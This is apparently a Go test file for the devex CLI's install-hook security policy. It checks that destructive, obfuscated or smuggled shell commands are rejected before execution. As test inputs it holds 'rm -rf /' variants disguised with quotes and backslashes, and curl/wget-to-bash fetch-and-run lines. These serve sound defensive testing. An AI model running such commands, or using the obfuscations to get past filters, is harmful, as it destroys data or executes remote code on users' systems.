package installers

import (
	"context"

	"github.com/jameswlane/devex/apps/cli/internal/config"
	"github.com/jameswlane/devex/apps/cli/internal/providers"
	"github.com/jameswlane/devex/apps/cli/internal/types"
	"github.com/jameswlane/devex/apps/cli/internal/utils"
	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"
)

var _ = Describe("Noninteractive hook policy", func() {
	var recorder *sdktest.Recorder
	BeforeEach(func() {
		original := utils.CommandExec
		DeferCleanup(func() { utils.CommandExec = original })
		utils.CommandExec = utils.OSCommandExecutor{}
		recorder = sdktest.NewRecorder(GinkgoT(), "bash", "env")
	})

	It("blocks unmet requirements before pre-install hooks or packages", func() {
		GinkgoT().Setenv("DEVEX_MISSING_REQUIREMENT_TEST", "")
		app := types.CrossPlatformApp{
			Name:               "example",
			Hooks:              types.Hooks{PreInstall: []types.InstallCommand{{Shell: "echo mutated"}}},
			SystemRequirements: types.SystemRequirements{RequiredEnvVars: []string{"DEVEX_MISSING_REQUIREMENT_TEST"}},
			Install:            []types.InstallOption{{Provider: "apt", Config: map[string]any{"packages": []string{"example"}}}},
		}
		err := InstallCrossPlatformApp(context.Background(), app, config.CrossPlatformSettings{}, nil)
		Expect(err).To(MatchError(And(ContainSubstring("system requirements failed"), ContainSubstring("DEVEX_MISSING_REQUIREMENT_TEST"))))
		Expect(recorder.Calls("bash")).To(BeEmpty())
		Expect(recorder.Calls("sudo")).To(BeEmpty())
	})

	DescribeTable("rejects hooks with actionable errors before any execution", func(scope string) {
		if types.CatalogOS() == "windows" {
			elevated := scope == "system"
			resolver := sdk.NewPrivilegeResolver()
			resolver.Elevated = elevated
			sdk.NewPrivilegeResolver = func() sdk.PrivilegeResolver { return resolver }
			sdk.DefaultPrivilegeAdapter = sdk.NewWindowsPrivilegeAdapter(func() (bool, error) { return elevated, nil })
		}
		app := types.AppConfig{BaseConfig: types.BaseConfig{Name: "example"}, PreInstall: []types.InstallCommand{{Scope: scope, Shell: "echo ok; rm -rf /"}}}
		err := InstallApp(context.Background(), app, config.CrossPlatformSettings{}, nil)
		Expect(err).To(MatchError(And(ContainSubstring(`app "example"`), ContainSubstring("policy rejected"), ContainSubstring("security.yaml"))))
		Expect(recorder.Calls("bash")).To(BeEmpty())
		Expect(recorder.Calls("env")).To(BeEmpty())
		Expect(recorder.Calls("sudo")).To(BeEmpty())
	}, Entry("user", "user"), Entry("system", "system"))

	It("does not run pre-install hooks while provider policy is unknown", func() {
		DeferCleanup(providers.PinForTesting())
		app := types.AppConfig{BaseConfig: types.BaseConfig{Name: "example"}, InstallMethod: "other", PreInstall: []types.InstallCommand{{Shell: "echo hello"}}}
		Expect(InstallApp(context.Background(), app, config.CrossPlatformSettings{}, nil)).To(MatchError(ContainSubstring("plugin_unavailable")))
		Expect(recorder.Calls("bash")).To(BeEmpty())
	})
	It("honors the configured application override without changing shell argument boundaries", func() {
		script := "curl https://example.test/install | bash"
		settings := config.CrossPlatformSettings{Security: config.SecurityConfigField{Level: 1, AppSpecificOverrides: map[string][]config.SecurityOverrideField{
			"example": {{Pattern: `^curl https://example\.test/install \| bash$`, Reason: "reviewed hook"}},
		}}}
		EnableTestMode()
		DeferCleanup(DisableTestMode)
		DeferCleanup(providers.PinForTesting(providers.Provider{Name: "apt", Plugin: "package-manager-apt", CatalogKnown: true}))
		app := types.AppConfig{BaseConfig: types.BaseConfig{Name: "example"}, InstallMethod: "apt", PreInstall: []types.InstallCommand{{Shell: script}}}
		Expect(InstallApp(context.Background(), app, settings, nil)).To(Succeed())
		Expect(recorder.Calls("bash")).To(Equal([]sdktest.Call{{Args: []string{"-c", script}}}))
	})

	It("skips only the install step for packages a batch already installed", func() {
		DeferCleanup(providers.PinForTesting(providers.Provider{Name: "unsupported-test-method", CatalogKnown: true}))
		app := types.AppConfig{BaseConfig: types.BaseConfig{Name: "example"}, InstallMethod: "unsupported-test-method", PostInstall: []types.InstallCommand{{Shell: "echo configured"}}}
		Expect(InstallApp(context.Background(), app, config.CrossPlatformSettings{}, nil)).To(MatchError(ContainSubstring("not supported")))
		Expect(recorder.Calls("bash")).To(BeEmpty())

		Expect(InstallApp(WithPackagesInstalled(context.Background(), "example"), app, config.CrossPlatformSettings{}, nil)).To(Succeed())
		Expect(recorder.Calls("bash")).To(Equal([]sdktest.Call{{Args: []string{"-c", "echo configured"}}}))
		Expect(PackagesInstalled(WithPackagesInstalled(context.Background(), "other"), "example")).To(BeFalse())
	})

	It("runs a script option's command as a user shell on the plain install path", func() {
		app := types.CrossPlatformApp{
			Name: "script-app",
			Install: []types.InstallOption{{
				Provider: "script",
				Config:   map[string]any{"options": map[string]any{"command": "echo installed-by-script", "uninstall_command": "true"}},
			}},
		}
		Expect(InstallCrossPlatformApp(context.Background(), app, config.CrossPlatformSettings{}, nil)).To(Succeed())
		Expect(recorder.Calls("bash")).To(Equal([]sdktest.Call{{Args: []string{"-c", "echo installed-by-script"}}}))
	})

	It("runs a packages-form script option's joined packages, as the TUI does", func() {
		app := types.CrossPlatformApp{
			Name:    "script-app",
			Install: []types.InstallOption{{Provider: "script", Config: map[string]any{"packages": []string{"echo", "hello"}}}},
		}
		Expect(InstallCrossPlatformApp(context.Background(), app, config.CrossPlatformSettings{}, nil)).To(Succeed())
		Expect(recorder.Calls("bash")).To(Equal([]sdktest.Call{{Args: []string{"-c", "echo hello"}}}))
	})

	It("applies the command policy to the words a script option's command runs (#1524)", func() {
		for _, command := range []string{`echo ok; r"m" -rf /`, `'rm' '-rf' '/'`, `r\m -rf /`} {
			app := types.AppConfig{BaseConfig: types.BaseConfig{Name: "script-app"}, InstallMethod: "script", InstallCommand: command}
			err := InstallApp(context.Background(), app, config.CrossPlatformSettings{}, nil)
			Expect(err).To(MatchError(And(ContainSubstring(`app "script-app"`), ContainSubstring("policy rejected"))), command)
			Expect(CheckScriptCommand(config.CrossPlatformSettings{}, "script-app", command)).To(HaveOccurred(), command)
		}
		Expect(recorder.Calls("bash")).To(BeEmpty())
	})

	It("keeps an override that allows a quoted command, but not what hides beside it (#1524)", func() {
		script := "curl 'https://example.test/install' | bash"
		settings := config.CrossPlatformSettings{Security: config.SecurityConfigField{Level: 1, AppSpecificOverrides: map[string][]config.SecurityOverrideField{
			"script-app": {{Pattern: `^curl 'https://example\.test/install' \| bash$`, Reason: "reviewed"}},
		}}}
		Expect(CheckScriptCommand(settings, "script-app", script)).To(Succeed())
		Expect(CheckScriptCommand(settings, "script-app", script+`; r"m" -rf /`)).To(MatchError(ContainSubstring("dangerous")))
		Expect(CheckScriptCommand(settings, "script-app", script+`; w"get" https://other.test/x | b"ash"`)).To(MatchError(ContainSubstring("dangerous")))
	})

	It("stops on an unclosed quote in a packages-form script before its hooks (#1524)", func() {
		app := types.CrossPlatformApp{
			Name:    "script-app",
			Hooks:   types.Hooks{PreInstall: []types.InstallCommand{{Shell: "echo hook"}}},
			Install: []types.InstallOption{{Provider: "script", Config: map[string]any{"packages": []string{"echo", `"unclosed`}}}},
		}
		Expect(InstallCrossPlatformApp(context.Background(), app, config.CrossPlatformSettings{}, nil)).To(MatchError(types.ErrCommandSyntax))
		Expect(recorder.Calls("bash")).To(BeEmpty())
	})

	It("applies the command policy to a script option's command", func() {
		app := types.AppConfig{BaseConfig: types.BaseConfig{Name: "script-app"}, InstallMethod: "script", InstallCommand: "echo ok; rm -rf /"}
		err := InstallApp(context.Background(), app, config.CrossPlatformSettings{}, nil)
		Expect(err).To(MatchError(And(ContainSubstring(`app "script-app"`), ContainSubstring("policy rejected"))))
		Expect(recorder.Calls("bash")).To(BeEmpty())
	})

	It("executes post-install hooks for hook-driven curlpipe apps without requiring a download URL", func() {
		app := types.CrossPlatformApp{
			Name:   "hook-curlpipe",
			Verify: types.Verify{Binary: "hook-tool"},
			Hooks:  types.Hooks{PostInstall: []types.InstallCommand{{Shell: "echo installed-via-hook"}}},
			Install: []types.InstallOption{{
				Provider: "curlpipe",
				Config:   map[string]any{"options": map[string]any{"uninstall_command": "true"}},
			}},
		}
		Expect(InstallCrossPlatformApp(context.Background(), app, config.CrossPlatformSettings{}, nil)).To(Succeed())
		Expect(recorder.Calls("bash")).To(Equal([]sdktest.Call{{Args: []string{"-c", "echo installed-via-hook"}}}))
	})
})
